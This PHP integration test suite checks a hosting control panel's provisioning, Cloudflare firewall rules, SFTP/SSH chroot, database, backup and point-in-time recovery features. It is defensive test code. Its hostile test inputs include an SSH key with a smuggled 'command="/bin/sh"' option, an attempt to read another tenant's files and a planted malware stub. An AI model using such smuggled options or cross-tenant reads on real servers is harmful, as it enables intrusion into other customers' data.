    $site = Itest::$db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same('active', $site['status']);
    assert_true(posix_getpwnam($site['system_user']) !== false, 'linux user exists');

    $home = "/srv/mh-test/sites/{$site['system_user']}";
    assert_true(is_file("{$home}/public/index.php"), 'placeholder index.php');
    assert_same('0755', substr(sprintf('%o', fileperms($home)), -4), 'root-owned chroot home');
    assert_same('root', posix_getpwuid(fileowner($home))['name']);
    assert_same('2750', substr(sprintf('%o', fileperms("{$home}/public")), -4));
    assert_same('www-data', posix_getgrgid(filegroup("{$home}/public"))['name']);
    assert_true(is_file('/etc/php/' . Itest::$php . "/fpm/pool.d/managehost-{$site['system_user']}.conf"), 'fpm pool');

    $zone = Itest::$db->first('SELECT * FROM zones WHERE id = ?', [$site['zone_id']]);
    assert_same('alice-shop.test', $zone['name']);
    assert_same('pending', $zone['status']);
    $cfZone = $zone['cf_zone_id'];
    assert_same('strict', Itest::$cf->settings[$cfZone]['ssl']);
    assert_same('on', Itest::$cf->settings[$cfZone]['always_use_https']);
    assert_same(true, Itest::$cf->originPulls[$cfZone]);

    $records = array_values(Itest::$cf->records[$cfZone]);
    $byType = array_column($records, null, 'type');
    assert_same('192.0.2.10', $byType['A']['content']);
    assert_same('2001:db8::10', $byType['AAAA']['content']);
    assert_same('alice-shop.test', $byType['CNAME']['content']);
    assert_true($byType['A']['proxied'] && $byType['CNAME']['proxied'], 'records are proxied');
    assert_same(3, count(json_decode($site['dns_record_ids'], true)));

    $cert = openssl_x509_parse((string) file_get_contents('/srv/mh-test/ssl/alice-shop.test.crt'));
    assert_true(str_contains($cert['extensions']['subjectAltName'] ?? $cert['subject']['CN'], 'alice-shop.test'));
    assert_same(['alice-shop.test', 'www.alice-shop.test'], Itest::$cf->certificates[$site['cf_cert_id']]['hostnames']);
    assert_same('0600', substr(sprintf('%o', fileperms('/srv/mh-test/ssl/alice-shop.test.key')), -4));

    $vhost = (string) file_get_contents('/etc/nginx/managehost/sites/alice-shop.test.conf');
    assert_true(str_contains($vhost, 'ssl_verify_client on;'));
    exec('nginx -t 2>&1', $out, $code);
    assert_same(0, $code, implode("\n", $out));
});

test('integration: new zones get Cloudflare WAF rules, and bans reach the edge list', function () {
    $zone = Itest::$db->first("SELECT * FROM zones WHERE name = 'alice-shop.test'");
    $rules = Itest::$cf->rulesets[$zone['cf_zone_id']] ?? [];
    assert_same(['managehost_blocklist', 'managehost_probes', 'managehost_bots', 'managehost_challenge'], array_column($rules['http_request_firewall_custom'] ?? [], 'ref'));
    assert_same(['managehost_login_ratelimit'], array_column($rules['http_ratelimit'] ?? [], 'ref'));
    assert_true($zone['security_synced_at'] !== null && $zone['security_message'] === null);

    $fw = new \ManageHost\Security\Firewall(Itest::$db, Itest::$cf->client());
    $items = fn () => array_column(array_values(current(Itest::$cf->listItems) ?: []), 'ip');

    assert_same('198.51.100.23', $fw->ban('198.51.100.23', 'managehost-probes', 'fail2ban', 3600));
    assert_same('2a01:4f8:1:2::/64', $fw->ban('2a01:4f8:1:2::abcd', 'wp brute force', 'fail2ban', 3600));
    assert_same(['198.51.100.23', '2a01:4f8:1:2::/64'], $items());
    $fw->ban('198.51.100.23', 'repeat offender', 'manual');            // admin makes it permanent
    assert_same(2, count($items()), 'no duplicate list items');
    assert_same(false, $fw->unban('198.51.100.23', 'fail2ban'), "fail2ban's unban leaves a manual ban alone");
    assert_same(null, Itest::$db->scalar("SELECT expires_at FROM blocked_ips WHERE ip = '198.51.100.23'"));
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $fw->ban('192.0.2.10', 'x'), 'own server IP refused');

    Itest::$db->query("UPDATE blocked_ips SET expires_at = UTC_TIMESTAMP() - INTERVAL 1 MINUTE WHERE source = 'fail2ban'");
    assert_same(1, $fw->expire());
    assert_same(['198.51.100.23'], $items());

    // Drift between Cloudflare and the database is repaired.
    $listId = array_key_first(Itest::$cf->listItems);
    Itest::$cf->listItems[$listId] = ['stray' => ['id' => 'stray', 'ip' => '203.0.113.99']];
    assert_same(['added' => 1, 'removed' => 1], $fw->reconcile());
    assert_same(['198.51.100.23'], $items());
    assert_true($fw->unban('198.51.100.23'));
    assert_same([], $items());
});

test('integration: a subdomain site reuses the owner\'s zone', function () {
    $id = Itest::sites()->create(Itest::$alice, 'blog.alice-shop.test', Itest::$php, false, (int) Itest::$alice['id']);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    assert_same(1, (int) Itest::$db->scalar('SELECT COUNT(*) FROM zones'));
    $site = Itest::$db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same((int) Itest::$db->scalar('SELECT id FROM zones'), (int) $site['zone_id']);
});

test('integration: customers cannot attach to zones they do not own', function () {
    Itest::sites()->create(Itest::$bob, 'evil.alice-shop.test', Itest::$php, false, (int) Itest::$bob['id']);
    $job = Itest::work();
    assert_same('failed', $job['status']);
    assert_true(str_contains($job['log'], 'belongs to another account'), $job['log']);

    Itest::$cf->addZone('platform.test');
    Itest::sites()->create(Itest::$bob, 'shop.platform.test', Itest::$php, false, (int) Itest::$bob['id']);
    $job = Itest::work();
    assert_same('failed', $job['status']);
    assert_true(str_contains($job['log'], 'ask an administrator'), $job['log']);
    assert_same(0, count(glob('/etc/nginx/managehost/sites/*platform*') ?: []), 'no vhost written');
});

test('integration: an API site gets the API security profile (no challenges, API rate limit)', function () {
    $id = Itest::sites()->create(Itest::$bob, 'bob-api.test', Itest::$php, false, (int) Itest::$admin['id'], 'api');
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    $createLog = (string) Itest::$db->scalar("SELECT log FROM jobs WHERE site_id = ? AND type = 'site.create'", [$id]);
    assert_true(str_contains($createLog, 'api profile'), $createLog);
    $zone = Itest::$db->first("SELECT * FROM zones WHERE name = 'bob-api.test'");
    $cf = $zone['cf_zone_id'];
    assert_same(false, Itest::$cf->botFight[$cf]);
    assert_same('off', Itest::$cf->settings[$cf]['browser_check']);
    assert_same('essentially_off', Itest::$cf->settings[$cf]['security_level']);
    assert_same('on', Itest::$cf->settings[$cf]['http3']);
    $custom = Itest::$cf->rulesets[$cf]['http_request_firewall_custom'];
    assert_same([], array_values(array_filter($custom, fn ($r) => $r['action'] !== 'block')), 'API zones never challenge');
    assert_same(['managehost_api_ratelimit'], array_column(Itest::$cf->rulesets[$cf]['http_ratelimit'], 'ref'));
    assert_same('api', json_decode($zone['security'], true)['profile']);
    assert_same('api', Itest::$db->scalar('SELECT app_type FROM sites WHERE id = ?', [$id]));
});

test('integration: managed by default — customer logins, limits and admin-created resources', function () {
    $db = Itest::$db;
    // Customers exist as records; they only sign in when portal access is on.
    $db->update('users', ['password_hash' => \ManageHost\Core\Auth::hash('customer-pass-123'), 'portal_access' => 0], 'id = ?', [Itest::$bob['id']]);
    assert_same(null, \ManageHost\Core\Auth::attempt('bob@example.test', 'customer-pass-123', '192.0.2.50'), 'no portal access: cannot sign in');
    $db->update('users', ['portal_access' => 1], 'id = ?', [Itest::$bob['id']]);
    assert_true(\ManageHost\Core\Auth::attempt('bob@example.test', 'customer-pass-123', '192.0.2.50') !== null, 'portal access: can sign in');
    $db->update('users', ['portal_access' => 0], 'id = ?', [Itest::$admin['id']]);
    $db->update('users', ['password_hash' => \ManageHost\Core\Auth::hash('admin-pass-1234')], 'id = ?', [Itest::$admin['id']]);
    assert_true(\ManageHost\Core\Auth::attempt('admin@example.test', 'admin-pass-1234', '192.0.2.50') !== null, 'admins always sign in');

    // Limits restrict a customer acting for themselves, never an admin acting for them.
    $db->update('users', ['max_sites' => 0, 'max_databases' => 0], 'id = ?', [Itest::$bob['id']]);
    $bob = $db->first('SELECT * FROM users WHERE id = ?', [Itest::$bob['id']]);
    $e = assert_throws(\ManageHost\Core\ValidationException::class, fn () => Itest::sites()->create($bob, 'bob-self.test', Itest::$php, false, (int) $bob['id']));
    assert_true(str_contains($e->errors['domain'], 'limit'), $e->errors['domain']);
    $siteId = Itest::sites()->create($bob, 'bob-managed.test', Itest::$php, false, (int) Itest::$admin['id']);
    assert_same((int) $bob['id'], (int) $db->scalar('SELECT user_id FROM sites WHERE id = ?', [$siteId]));

    // An admin creating a database for a customer's site: owned by that customer, named with their ID.
    $dbs = new DatabaseService($db, Itest::$queue);
    [$dbId, $name] = $dbs->create(Itest::$admin, 'shopdb', $siteId, (int) Itest::$admin['id']);
    assert_same("u{$bob['id']}_shopdb", $name);
    assert_same((int) $bob['id'], (int) $db->scalar('SELECT user_id FROM `databases` WHERE id = ?', [$dbId]));
    // ...while a customer can't attach a database to someone else's site.
    $alice = $db->first('SELECT * FROM users WHERE id = ?', [Itest::$alice['id']]);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $dbs->create($alice, 'steal', $siteId, (int) $alice['id']));

    // Leave the queue clean for the next tests.
    $db->query("DELETE FROM jobs WHERE status = 'queued'");
    $db->query('DELETE FROM `databases` WHERE id = ?', [$dbId]);
    $db->query('DELETE FROM sites WHERE id = ?', [$siteId]);
    $db->update('users', ['max_sites' => 5, 'max_databases' => 10, 'portal_access' => 1], 'id = ?', [Itest::$bob['id']]);
});

test('integration: suspend, restore and reissue certificate', function () {
    $site = Itest::$db->first("SELECT * FROM sites WHERE domain = 'alice-shop.test'");
    $svc = Itest::sites();
    $svc->queue($site, 'site.suspend', 1);
    assert_same('done', Itest::work()['status']);
    assert_true(str_contains((string) file_get_contents('/etc/nginx/managehost/sites/alice-shop.test.conf'), 'return 503'));
    $svc->queue($site, 'site.unsuspend', 1);
    assert_same('done', Itest::work()['status']);
    assert_same('active', Itest::$db->scalar('SELECT status FROM sites WHERE id = ?', [$site['id']]));

    $old = $site['cf_cert_id'];
    $svc->queue($site, 'site.reissue_certificate', 1);
    assert_same('done', Itest::work()['status']);
    $new = Itest::$db->scalar('SELECT cf_cert_id FROM sites WHERE id = ?', [$site['id']]);
    assert_true($new !== $old, 'new certificate id');
    assert_same(true, Itest::$cf->certificates[$old]['revoked']);
});

test('integration: SFTP chroot, SSH keys (no passwords) and shell access via a real sshd', function () {
    if (!is_executable('/usr/sbin/sshd') || !is_executable('/usr/bin/sftp')) {
        echo "    (skipped: openssh-server/client not installed)\n";
        return;
    }
    $site = Itest::$db->first("SELECT * FROM sites WHERE domain = 'alice-shop.test'");
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";
    $access = new \ManageHost\Services\AccessService(Itest::$db, Itest::$queue);

    // sshd with the installer's drop-in on a private port.
    @mkdir('/run/sshd', 0755);
    copy(dirname(MH_ROOT) . '/installer/templates/sshd-managehost.conf', '/etc/ssh/sshd_config.d/10-managehost.conf');
    exec('ssh-keygen -A 2>&1');
    exec('pkill -f "sshd -p 2222" 2>/dev/null');
    exec('/usr/sbin/sshd -t 2>&1', $out, $code);
    assert_same(0, $code, 'sshd -t: ' . implode("\n", $out));
    @unlink('/tmp/mh-sshd.log');
    exec('/usr/sbin/sshd -p 2222 -o ListenAddress=127.0.0.1 -E /tmp/mh-sshd.log 2>&1', $out, $code);
    assert_same(0, $code, implode("\n", $out));
    usleep(300000);

    $tmp = sys_get_temp_dir() . '/mh-ssh-test';
    exec('rm -rf ' . escapeshellarg($tmp));
    mkdir($tmp, 0700);
    exec("ssh-keygen -q -t ed25519 -N '' -C laptop -f {$tmp}/id 2>&1");
    file_put_contents("{$tmp}/hello.txt", "hello from sftp\n");
    $opts = "-P 2222 -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR";
    $sftp = function (string $batch, bool $password = false, string $pw = '') use ($tmp, $opts, $user): array {
        file_put_contents("{$tmp}/batch", $batch);
        $auth = $password
            ? 'SSHPASS=' . escapeshellarg($pw) . " sshpass -e sftp -o PubkeyAuthentication=no -o PreferredAuthentications=password"
            : "sftp -i {$tmp}/id -o BatchMode=yes -o PasswordAuthentication=no";
        // `sftp -b` forces BatchMode (no password prompts), so feed passwords' batches on stdin.
        $batchArg = $password ? "< {$tmp}/batch" : "-b {$tmp}/batch";
        exec("cd {$tmp} && {$auth} {$opts} " . ($password ? "{$user}@127.0.0.1 {$batchArg}" : "{$batchArg} {$user}@127.0.0.1") . " 2>&1", $o, $c);
        return [$c, implode("\n", $o)];
    };
    $ssh = function (string $cmd) use ($tmp, $user): array {
        exec("ssh -i {$tmp}/id -p 2222 -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR {$user}@127.0.0.1 " . escapeshellarg($cmd) . ' 2>&1', $o, $c);
        return [$c, implode("\n", $o)];
    };

    // Customers can't enable a shell; keys with options are rejected.
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $access->setMode($site, 'ssh', false, 2));
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $access->addKey($site, 'x', 'command="/bin/sh" ' . file_get_contents("{$tmp}/id.pub"), 2));

    // Off by default: the key is refused.
    $access->addKey($site, '', (string) file_get_contents("{$tmp}/id.pub"), 2);
    assert_same('done', Itest::work()['status']);
    [$code] = $sftp("pwd\n");
    assert_true($code !== 0, 'login refused while access is off');

    // SFTP only: chrooted to the site home.
    $access->setMode($site, 'sftp', false, 2);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    assert_same("root:root 755", trim((string) shell_exec("stat -c '%U:%G %a' {$home}")));
    assert_same('/usr/sbin/nologin', posix_getpwnam($user)['shell']);
    assert_true(str_contains((string) file_get_contents("/etc/ssh/managehost_keys/{$user}"), 'ssh-ed25519 '), 'keys file written');

    [$code, $out] = $sftp("pwd\nls /\nput hello.txt /public/hello.txt\ncd /etc\n");
    assert_true(str_contains($out, 'Remote working directory: /public'), 'starts in /public: ' . $out);
    assert_true(str_contains($out, 'public') && str_contains($out, 'logs'), 'sees only the site home: ' . $out);
    assert_true(str_contains($out, 'No such file or directory') || $code !== 0, 'cannot leave the chroot: ' . $out);
    assert_same("hello from sftp\n", file_get_contents("{$home}/public/hello.txt"));
    assert_same("{$user}:www-data 644", trim((string) shell_exec("stat -c '%U:%G %a' {$home}/public/hello.txt")), 'uploads readable by nginx');
    assert_same("{$user}:www-data 2750", trim((string) shell_exec("stat -c '%U:%G %a' {$home}/public")), 'the folder keeps other users out');
    [$code, $out] = $ssh('id');
    assert_true(!str_contains($out, 'uid='), 'no shell in SFTP mode: ' . $out);

    // Keys only: even a password left on the account from before v0.75.0 doesn't get anyone in.
    $password = 'old-password-123';
    exec('usermod -p ' . escapeshellarg(crypt($password, '$6$rounds=5000$abcdefghijklmnop$')) . ' ' . escapeshellarg($user));
    [$code, $out] = $sftp("pwd\n", true, $password);
    assert_true($code !== 0, 'password login refused: ' . $out);

    // Shell access (admin only), still unable to read other sites.
    $access->setMode($site, 'ssh', true, 1);
    assert_same('done', Itest::work()['status']);
    $other = $user === 'mh_site2' ? 'mh_site3' : 'mh_site2';
    [$code, $out] = $ssh("id -un; ls /srv/mh-test/sites/ 2>&1; cat /srv/mh-test/sites/{$other}/public/index.php 2>&1 | head -1");
    assert_true(str_starts_with($out, $user), $out);
    assert_true(str_contains($out, 'Permission denied'), 'other sites unreadable: ' . $out);

    // Removing the key and turning access off locks everything out.
    $key = Itest::$db->first('SELECT id FROM ssh_keys WHERE site_id = ?', [$site['id']]);
    $access->removeKey($site, (int) $key['id'], 2);
    $access->setMode($site, 'disabled', false, 2);
    Itest::work();
    assert_true(!is_file("/etc/ssh/managehost_keys/{$user}"), 'keys file removed');
    [$code] = $sftp("pwd\n", true, $password);
    assert_true($code !== 0, 'password refused once access is off');
    exec('pkill -f "sshd -p 2222"');
});

test('integration: database create, password reset and drop on Percona/MySQL', function () {
    $site = Itest::$db->first("SELECT * FROM sites WHERE domain = 'alice-shop.test'");
    $svc = new DatabaseService(Itest::$db, Itest::$queue);
    [$id, $name, $user, $password] = $svc->create(Itest::$alice, 'shop', (int) $site['id'], (int) Itest::$alice['id']);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    assert_true(!str_contains($job['payload'], $password), 'password scrubbed from the job payload');

    $tcp = new PDO('mysql:host=127.0.0.1;dbname=' . $name, $user, $password, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
    assert_throws(PDOException::class, fn () => $tcp->exec('CREATE TABLE t (id INT)'), 'the app user cannot change tables');
    Itest::$root->exec("CREATE TABLE `{$name}`.t (id INT)");
    $sock = new PDO("mysql:unix_socket=/var/run/mysqld/mysqld.sock;dbname={$name}", $user, $password);
    assert_same(1, count($sock->query('SHOW TABLES')->fetchAll()));
    assert_throws(PDOException::class, fn () => $tcp->exec('CREATE DATABASE u2_other'));

    $row = Itest::$db->first('SELECT * FROM `databases` WHERE id = ?', [$id]);
    $newPassword = $svc->resetPassword($row, 1);
    assert_same('done', Itest::work()['status']);
    new PDO('mysql:host=127.0.0.1;dbname=' . $name, $user, $newPassword);
    assert_throws(PDOException::class, fn () => new PDO('mysql:host=127.0.0.1;dbname=' . $name, $user, $password));

    // Rotating it also updates the site's settings that name it, and only those.
    $env = new \ManageHost\Services\EnvironmentService(Itest::$db, Itest::$queue);
    $env->set($site, 'DB_DATABASE', $name, false, 1, false);
    $env->set($site, 'DB_PASSWORD', $newPassword, true, 1, false);
    $env->set($site, 'MAIL_PASSWORD', 'not-a-database', true, 1, false);
    $rotated = $svc->resetPassword($row, 1);
    assert_same(['DB_PASSWORD'], $svc->passwordToSite($row, $rotated, 1));
    $sealed = static fn (string $n) => \ManageHost\Nodes\Sealer::fromVault((string) Itest::$db->scalar('SELECT sealed FROM site_env WHERE site_id = ? AND name = ?', [$site['id'], $n]));
    assert_same([$rotated, 'not-a-database'], [$sealed('DB_PASSWORD'), $sealed('MAIL_PASSWORD')]);
    assert_true((bool) Itest::$db->scalar("SELECT 1 FROM jobs WHERE site_id = ? AND type = 'site.env_sync' AND status = 'queued'", [$site['id']]), 'the settings are published');
    Itest::work();
    new PDO('mysql:host=127.0.0.1;dbname=' . $name, $user, $rotated);
    assert_same([], $svc->passwordToSite(['site_id' => null, 'name' => $name], 'x', 1), 'a database with no site changes nothing');
    foreach (['DB_DATABASE', 'DB_PASSWORD', 'MAIL_PASSWORD'] as $n) {
        $env->delete($site, (int) Itest::$db->scalar('SELECT id FROM site_env WHERE site_id = ? AND name = ?', [$site['id'], $n]), 1);
    }
    Itest::work();

    $svc->delete($row, 1);
    assert_same('done', Itest::work()['status']);
    assert_same(false, Itest::$root->query("SHOW DATABASES LIKE '{$name}'")->fetch());
    assert_same(0, (int) Itest::$root->query("SELECT COUNT(*) FROM mysql.user WHERE user = '{$user}'")->fetchColumn());
});

test('integration: encrypted S3 backup and restore of site files and databases', function () {
    if (!getenv('MH_TEST_S3')) {
        echo "    (skipped: set MH_TEST_S3 to an S3 endpoint, e.g. moto_server)\n";
        return;
    }
    $site = Itest::$db->first("SELECT * FROM sites WHERE domain = 'alice-shop.test'");
    $home = "/srv/mh-test/sites/{$site['system_user']}";
    [$dbId, $name, $user, $pw] = (new DatabaseService(Itest::$db, Itest::$queue))->create(Itest::$alice, 'store', (int) $site['id'], (int) Itest::$alice['id']);
    assert_same('done', Itest::work()['status']);
    Itest::$root->exec("CREATE TABLE `{$name}`.orders (id INT PRIMARY KEY, total DECIMAL(8,2))");
    $pdo = new PDO("mysql:host=127.0.0.1;dbname={$name}", $user, $pw);
    $pdo->exec('INSERT INTO orders VALUES (1, 19.99), (2, 5.00)');
    file_put_contents("{$home}/public/page.html", 'original');

    Itest::$queue->dispatch('site.backup', ['site_id' => (int) $site['id']], 2, (int) $site['id']);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    $backup = Itest::$db->first("SELECT * FROM backups WHERE site_id = ? ORDER BY id DESC", [$site['id']]);
    assert_same('done', $backup['status']);
    assert_same(1, (int) $backup['encrypted']);
    $aliceKey = (string) Itest::$db->scalar('SELECT key_id FROM backup_keys WHERE user_id = ? AND retired_at IS NULL', [Itest::$alice['id']]);
    assert_same($aliceKey, $backup['key_id'], 'encrypted with the customer\'s own key');
    assert_true(str_starts_with($backup['storage_key'], 'itest/panel.platform.test/sites/alice-shop.test/'), $backup['storage_key']);
    assert_true(str_ends_with($backup['storage_key'], '.tar.mhenc'));

    // The stored object is ciphertext: no plaintext SQL or file content inside.
    $s3 = \ManageHost\Backup\S3Client::fromConfig(\ManageHost\Core\Config::get('backups.s3'));
    $raw = tempnam(sys_get_temp_dir(), 'mhb');
    $s3->getFile($backup['storage_key'], $raw);
    $bytes = (string) file_get_contents($raw);
    assert_true(str_starts_with($bytes, "MHBACKUP2\n") && !str_contains($bytes, 'manifest.json'), 'encrypted at rest');
    unlink($raw);

    // Damage things, then restore.
    file_put_contents("{$home}/public/page.html", 'defaced');
    file_put_contents("{$home}/public/malware.php", '<?php evil();');
    $pdo->exec('DELETE FROM orders');
    Itest::$queue->dispatch('site.restore', ['site_id' => (int) $site['id'], 'backup_id' => (int) $backup['id']], 2, (int) $site['id']);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    assert_same('original', file_get_contents("{$home}/public/page.html"));
    assert_true(!is_file("{$home}/public/malware.php"), 'files added after the backup are gone');
    assert_same("{$site['system_user']}:www-data 2750", trim((string) shell_exec("stat -c '%U:%G %a' {$home}/public")));
    assert_same('2', (string) $pdo->query('SELECT COUNT(*) FROM orders')->fetchColumn());

    // Server backup contains every database and the config, and pruning keeps the newest.
    Itest::$queue->dispatch('server.backup', [], 1);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    Itest::$db->query("UPDATE backups SET started_at = UTC_TIMESTAMP() - INTERVAL 30 DAY");
    Itest::$queue->dispatch('site.backup', ['site_id' => (int) $site['id']], 2, (int) $site['id']);
    Itest::work();
    $manager = \ManageHost\Backup\BackupManager::fromConfig(Itest::$db, new TestSystem());
    $oldKey = $backup['storage_key'];
    assert_same(1, $manager->prune(14), 'old site backup pruned; the only server backup is kept');
    assert_same(2, (int) Itest::$db->scalar('SELECT COUNT(*) FROM backups'));
    $stored = array_column($s3->list('itest/'), 'key');
    assert_true(!in_array($oldKey, $stored, true), 'pruned object deleted from S3');
    foreach (Itest::$db->all('SELECT storage_key FROM backups') as $row) {
        assert_true(in_array($row['storage_key'], $stored, true), "kept object {$row['storage_key']} still in S3");
    }

    // Frequent backups: a databases-only backup restores the databases and leaves files alone.
    Itest::$db->update('sites', ['backup_frequency' => 'frequent'], 'id = ?', [$site['id']]);
    $dbOnly = $manager->backupSite((int) $site['id'], 'manual', 'database');
    assert_same('database', Itest::$db->scalar('SELECT scope FROM backups WHERE id = ?', [$dbOnly]));
    file_put_contents("{$home}/public/page.html", 'edited after');
    $pdo->exec('DELETE FROM orders');
    $manager->restoreSite($dbOnly);
    assert_same('2', (string) $pdo->query('SELECT COUNT(*) FROM orders')->fetchColumn(), 'databases restored');
    assert_same('edited after', file_get_contents("{$home}/public/page.html"), 'files untouched by a databases-only restore');
    file_put_contents("{$home}/public/page.html", 'original');

    // The hourly run: an off-hour gives a databases-only backup, and running twice in an hour does nothing more.
    $daily = \ManageHost\Backup\BackupManager::dailyHour();
    for ($offHour = time(); (int) gmdate('G', $offHour) !== ($daily + 1) % 24; $offHour -= 3600) {
    }
    $before = (int) Itest::$db->scalar('SELECT COUNT(*) FROM backups');
    $r = $manager->runScheduled($offHour);
    assert_same(1, $r['ok'], json_encode($r));
    assert_same('database', Itest::$db->scalar("SELECT scope FROM backups WHERE trigger_type = 'schedule' ORDER BY id DESC LIMIT 1"));
    $r = $manager->runScheduled($offHour);
    assert_same(0, $r['ok'], 'already done this hour');
    assert_true((int) Itest::$db->scalar('SELECT COUNT(*) FROM backups') >= $before + 1);
    Itest::$db->update('sites', ['backup_frequency' => 'daily'], 'id = ?', [$site['id']]);
});

test('integration: point-in-time recovery puts a database back as it was at a moment, from a backup and shipped binary log', function () {
    if (!getenv('MH_TEST_S3')) {
        echo "    (skipped: set MH_TEST_S3)\n";
        return;
    }
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'alice-shop.test'");
    $service = new DatabaseService($db, Itest::$queue);
    [$dbId, $name, $user, $pw] = $service->create(Itest::$alice, 'ledger', (int) $site['id'], (int) Itest::$alice['id']);
    assert_same('done', Itest::work()['status']);
    @unlink(\ManageHost\Provisioning\Paths::backups() . "/binlog-state.json");
    $system = new \ManageHost\Provisioning\System();
    $manager = \ManageHost\Backup\BackupManager::fromConfig($db, $system);
    $pitr = \ManageHost\Backup\PointInTime::fromConfig($db, $system);
    try {
        assert_same(0, $pitr->ship(1), 'the first round only notes where the log stands');
        $admin = new PDO("mysql:unix_socket=/var/run/mysqld/mysqld.sock;dbname={$name}", 'root', '', [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
        $admin->exec('CREATE TABLE entries (id INT AUTO_INCREMENT PRIMARY KEY, note VARCHAR(40))');
        $app = new PDO("mysql:host=127.0.0.1;dbname={$name}", $user, $pw, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
        $app->exec("INSERT INTO entries (note) VALUES ('in the backup')");
        $base = $manager->backupSite((int) $site['id'], 'manual', 'database');
        $app->exec("INSERT INTO entries (note) VALUES ('after the backup')");
        $app->exec("UPDATE entries SET note = 'changed after' WHERE id = 1");
        $admin->exec('ALTER TABLE entries ADD COLUMN extra INT NULL'); // a deploy's migration
        $app->exec("INSERT INTO entries (note, extra) VALUES ('with extra', 7)");
        assert_same(1, $pitr->ship(1), 'one segment for the changes');
        $segment = $db->first("SELECT * FROM backups WHERE kind = 'binlog' AND label = ? ORDER BY id DESC", [$name]);
        assert_true($segment['verified_at'] !== null && str_contains((string) $segment['storage_key'], "/binlog/{$name}/"), (string) $segment['storage_key']);
        assert_same((string) $db->scalar('SELECT key_id FROM backup_keys WHERE user_id = ? AND retired_at IS NULL', [Itest::$alice['id']]), $segment['key_id'], 'encrypted with the customer\'s key');
        $db->update('servers', ['binlog_round_at' => '2020-01-01 00:00:00', 'binlog_errors' => 'old'], 'id = 1');
        assert_same(0, $pitr->ship(1), 'nothing new');
        $round = $db->first('SELECT binlog_round_at, binlog_errors FROM servers WHERE id = 1');
        assert_true(strtotime($round['binlog_round_at'] . ' UTC') > time() - 60 && $round['binlog_errors'] === null, 'a round with nothing to ship still leaves its mark: ' . json_encode($round));

        // Moments are to the second: wait for a fresh one, then the damage.
        sleep(1);
        $moment = time();
        sleep(1);
        $app->exec('DELETE FROM entries');
        $admin->exec('DROP TABLE entries');
        $admin->exec('CREATE TABLE planted (id INT)');

        $databaseRow = $db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]);
        assert_throws(\ManageHost\Core\ValidationException::class, fn () => $service->rewind($databaseRow, time() + 60, (int) Itest::$admin['id']), 'not in the future');
        $before = (int) $db->scalar("SELECT COUNT(*) FROM backups WHERE kind = 'site' AND site_id = ?", [$site['id']]);
        $jobId = $service->rewind($databaseRow, $moment, (int) Itest::$admin['id'], $moment + 120);
        $job = Itest::work();
        assert_same($jobId, (int) $job['id']);
        assert_same('done', $job['status'], $job['log']);
        assert_true(str_contains((string) $job['log'], "on top of backup #{$base}"), $job['log']);
        $rows = $admin->query('SELECT id, note, extra FROM entries ORDER BY id')->fetchAll(PDO::FETCH_NUM);
        assert_same([[1, 'changed after', null], [2, 'after the backup', null], [3, 'with extra', 7]], $rows);
        assert_same([], $admin->query("SHOW TABLES LIKE 'planted'")->fetchAll(), 'what came after the moment is gone');
        assert_same($before + 2, (int) $db->scalar("SELECT COUNT(*) FROM backups WHERE kind = 'site' AND site_id = ?", [$site['id']]), 'the state it replaced, and a new start');
        $app->exec("INSERT INTO entries (note) VALUES ('the app still works')");

        // The rewind starts a new chain: older backups can't be replayed across it.
        $again = $service->rewind($databaseRow, $moment, (int) Itest::$admin['id'], $moment + 120);
        $job = Itest::work();
        assert_same('failed', $job['status']);
        assert_true(str_contains((string) $job['log'], 'not shipped continuously'), (string) $job['log']);

        // Segments stay out of the backup lists.
        assert_true(!in_array('binlog', array_column($db->all('SELECT kind FROM backups WHERE site_id = ? AND kind <> \'binlog\'', [$site['id']]), 'kind'), true));
    } finally {
        $service->delete($db->first('SELECT * FROM `databases` WHERE id = ?', [$dbId]), (int) Itest::$admin['id']);
        Itest::work();
    }
});

test('integration: a restore test builds a private copy from a backup, checks it, and never touches the live site', function () {
    if (!getenv('MH_TEST_S3')) {
        echo "    (skipped: set MH_TEST_S3 to an S3 endpoint, e.g. moto_server)\n";
        return;
    }
    $db = Itest::$db;
    $site = $db->first("SELECT * FROM sites WHERE domain = 'alice-shop.test'");
    $home = "/srv/mh-test/sites/{$site['system_user']}";
    $live = (string) $db->scalar("SELECT name FROM `databases` WHERE site_id = ? AND status = 'active' ORDER BY id LIMIT 1", [$site['id']]);
    assert_true($live !== '', 'the shop has a database from the backup test');
    $pdo = new PDO('mysql:unix_socket=/var/run/mysqld/mysqld.sock', 'root', '');
    $env = new \ManageHost\Services\EnvironmentService($db, Itest::$queue);
    $env->set($site, 'DB_DATABASE', $live, false, 2, false);
    $env->set($site, 'DB_PASSWORD', 'the-live-password', true, 2, false);
    file_put_contents("{$home}/public/page.html", 'original');
    file_put_contents("{$home}/public/config.php", "<?php return ['database' => '{$live}', 'other' => '{$live}2'];");
    file_put_contents("{$home}/public/index.php", '<?php echo "shop ok";');
    // Shared files (a Laravel storage folder): the copy must get them even before it has a shared/ folder.
    if (!is_dir("{$home}/shared")) {
        mkdir("{$home}/shared", 02750);
        exec('chown ' . escapeshellarg($site['system_user']) . ':www-data ' . escapeshellarg("{$home}/shared"));
    }
    @mkdir("{$home}/shared/storage/backups", 0750, true);
    file_put_contents("{$home}/shared/storage/backups/.gitkeep", '');
    file_put_contents("{$home}/shared/storage/note.txt", 'kept');
